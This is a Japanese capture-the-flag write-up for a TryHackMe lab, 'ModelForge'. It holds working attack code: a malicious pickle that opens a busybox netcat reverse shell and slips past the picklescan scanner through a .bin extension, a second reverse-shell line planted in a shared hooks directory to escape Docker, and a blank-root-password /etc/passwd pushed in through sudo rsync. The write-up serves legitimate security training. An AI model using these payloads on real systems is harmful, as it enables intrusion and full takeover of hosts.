# Dotwut's ModelForge CTF

https://tryhackme.com/room/dotwutsmodelforge

## Enumeration

```shell
TARGET=10.146.185.112 && TARGET_DOMAIN=model.thm && sudo sed -i "/[[:space:]]$TARGET_DOMAIN/d" /etc/hosts && echo "$TARGET $TARGET_DOMAIN" | sudo tee -a /etc/hosts > /dev/null
```

### ポートスキャン

SSHとHTTPのみ。

```shell
sudo nmap -vv -sS -p- $TARGET

PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 63
```

HTTPのソースコメント

```html
<!--
  ModelForge staging build 1.4.2
  deps pinned: fastapi 0.115.6 | picklescan 0.0.30 | joblib 1.4.2
  TODO(dotwut): bump scanner before GA - the pinned rev has that open advisory
-->
```

CVE-2025-71342 は picklescan のRCE脆弱性だが、0.0.30未満とのことなので対象外と思われる。

```python
from idlelib.run import Executive
from types import SimpleNamespace

class EvilIdlelibRunExecutiveRuncode:
    def __reduce__(self):
        payload = "__import__('os').system('whoami')"
        fake_self = SimpleNamespace(locals={})
        return Executive.runcode, (fake_self, payload)
```

0.0.31 未満に、CVE-2025-10155（入力検証不備（CWE-20）に関する脆弱性）がある。通常のpickleファイルにPyTorch関連のファイル拡張子を付与することで、PickleScanのセキュリティチェックをすり抜けることができる。  
PyTorch 系の拡張子（.bin、.pt、.pth など）が付いていると PyTorch 向けのスキャン処理（scan_pytorch）へ振り分ける。

```python
import os
import pickle

class P:
    def __reduce__(self):
        return (os.system, ("busybox nc 192.168.128.188 8888 -e sh",))

with open("data.bin", "wb") as f:
    pickle.dump(P(), f)
```

拡張子 bin にして保存、アップロードするとリバースシェルを取れた。

```sh
$ nc -lnvp 8888
listening on [any] 8888 ...
connect to [192.168.128.188] from (UNKNOWN) [10.146.185.112] 45399
id
uid=1500(app) gid=1500(app) groups=1500(app)
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xtermd3acab67f028:/srv/app$ 
export TERM=xterm
d3acab67f028:/srv/app$ 
```

flag1発見。

```sh
d3acab67f028:/srv/app$ cat flag1.txt
cat flag1.txt
THM{[REDACTED]}
```

## Dockerエスケープ

開発ノートがあった。

```sh
d3acab67f028:/srv/app$ cat registry/notes.txt
cat registry/notes.txt
ModelForge — dev notes

Registry validation moved out of the API container (was crashing the API when
a model failed to load). The validation worker on the host now picks up
anything dropped in the shared registry hooks dir. Convenient for now — we can
drop debug scripts in there without rebuilding the container.

TODO: lock this down before GA
    — dotwut
```

hooksディレクトリが共有されていてホストから取得されているらしい。

```sh
d3acab67f028:/srv/app$ ls -al registry/hooks
ls -al registry/hooks
total 8
drwxrwxr-x    2 app      app           4096 Aug 19 23:41 .
drwxrwxr-x    3 app      app           4096 Nov 29 00:54 ..
```

シェルを置いてみる。

```sh
d3acab67f028:/srv/app$ echo 'busybox nc 192.168.128.188 8889 -e sh' > registry/hooks/rev.sh
echo 'busybox nc 192.168.128.188 8889 -e sh' > registry/hooks/rev.sh
d3acab67f028:/srv/app$ cat registry/hooks/rev.sh
cat registry/hooks/rev.sh
busybox nc 192.168.128.188 8889 -e sh
```

実行された。

```sh
$ nc -lnvp 8889                        
listening on [any] 8889 ...
connect to [192.168.128.188] from (UNKNOWN) [10.146.185.112] 35584
id
uid=1500(modelsvc) gid=1500(modelsvc) groups=1500(modelsvc)
```

ホストにエスケープできたことを確認。

```sh
modelsvc@modelforge:/$ ls -al
ls -al
total 68
drwxr-xr-x  18 root root  4096 Aug 19 23:41 .
drwxr-xr-x  18 root root  4096 Aug 19 23:41 ..
lrwxrwxrwx   1 root root     7 Aug 19 23:37 bin -> usr/bin
drwxr-xr-x   3 root root  4096 Aug 19 23:41 boot
drwxr-xr-x  16 root root  3180 Nov 29 00:54 dev
drwxr-xr-x  73 root root  4096 Nov 29 00:54 etc
drwxr-xr-x   3 root root  4096 Aug 20 00:25 home
lrwxrwxrwx   1 root root    30 Aug 19 23:38 initrd.img -> boot/initrd.img-6.1.0-15-amd64
lrwxrwxrwx   1 root root    30 Aug 19 23:38 initrd.img.old -> boot/initrd.img-6.1.0-15-amd64
lrwxrwxrwx   1 root root     7 Aug 19 23:37 lib -> usr/lib
lrwxrwxrwx   1 root root     9 Aug 19 23:37 lib64 -> usr/lib64
drwx------   2 root root 16384 Aug 19 23:37 lost+found
drwxr-xr-x   3 root root  4096 Aug 19 23:37 media
drwxr-xr-x   2 root root  4096 Aug 19 23:37 mnt
drwxr-xr-x   4 root root  4096 Aug 19 23:41 opt
dr-xr-xr-x 147 root root     0 Nov 29 00:54 proc
drwx------   3 root root  4096 Aug 19 23:41 root
drwxr-xr-x  19 root root   600 Nov 29 00:54 run
lrwxrwxrwx   1 root root     8 Aug 19 23:37 sbin -> usr/sbin
drwxr-xr-x   2 root root  4096 Aug 19 23:37 srv
dr-xr-xr-x  13 root root     0 Nov 29 00:54 sys
drwxrwxrwt   8 root root  4096 Nov 29 01:20 tmp
drwxr-xr-x  12 root root  4096 Aug 19 23:37 usr
drwxr-xr-x  11 root root  4096 Aug 19 23:37 var
lrwxrwxrwx   1 root root    27 Aug 19 23:38 vmlinuz -> boot/vmlinuz-6.1.0-15-amd64
lrwxrwxrwx   1 root root    27 Aug 19 23:38 vmlinuz.old -> boot/vmlinuz-6.1.0-15-amd64
```

flag2発見。

```sh
modelsvc@modelforge:/$ cat /home/modelsvc/flag2.txt
cat /home/modelsvc/flag2.txt
THM{[REDACTED]}
```

## 権限昇格

rootとして、/etc を同期して上書きできるようになっている。

```sh
modelsvc@modelforge:/$ sudo -l
sudo -l
Matching Defaults entries for modelsvc on modelforge:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User modelsvc may run the following commands on modelforge:
    (root) NOPASSWD: /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/
        /etc/
```

コピー元ディレクトリが存在しないので作成。

```sh
modelsvc@modelforge:/$ ls -al /opt/modelforge/shared-registry/etc/
ls -al /opt/modelforge/shared-registry/etc/
ls: cannot access '/opt/modelforge/shared-registry/etc/': No such file or directory

modelsvc@modelforge:/$ ls -al /opt/modelforge/shared-registry/    
ls -al /opt/modelforge/shared-registry/
total 16
drwxrwxr-x 3 modelsvc modelsvc 4096 Nov 29 00:54 .
drwxr-xr-x 3 modelsvc modelsvc 4096 Aug 19 23:41 ..
drwxrwxr-x 2 modelsvc modelsvc 4096 Nov 29 02:36 hooks
-rw-r--r-- 1 modelsvc modelsvc  366 Nov 29 00:54 notes.txt

modelsvc@modelforge:/$ mkdir /opt/modelforge/shared-registry/etc
```

rootユーザーのパスワードを無しにした passwd ファイルを準備。

```sh
modelsvc@modelforge:~$ cp /etc/passwd /home/modelsvc/passwd

modelsvc@modelforge:~$ sed -i 's/^root:x:0:0:/root::0:0:/' ./passwd

modelsvc@modelforge:~$ head ./passwd
root::0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
```

コピー元ディレクトリに配置。

```sh
modelsvc@modelforge:~$ cp ./passwd /opt/modelforge/shared-registry/etc/passwd
```

/etc へ同期。

```sh
modelsvc@modelforge:~$ sudo /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/
```

変更されたことを確認。

```sh
modelsvc@modelforge:~$ head /etc/passwd
head /etc/passwd
root::0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
```

root昇格成功。

```sh
modelsvc@modelforge:~$ su     
root@modelforge:/home/modelsvc# id
uid=0(root) gid=0(root) groups=0(root)
```

rootフラグを発見。

```sh
root@modelforge:/home/modelsvc# cat /root/flag3.txt
THM{[REDACTED]}
```

## 振り返り

- picklescan の CVE-2025-10155 は良い勉強になった。
- エスケープと昇格はわりと素直な問題で楽しめた。

## Tags

#tags:picklescan脆弱性 #tags:docker #tags:rsync
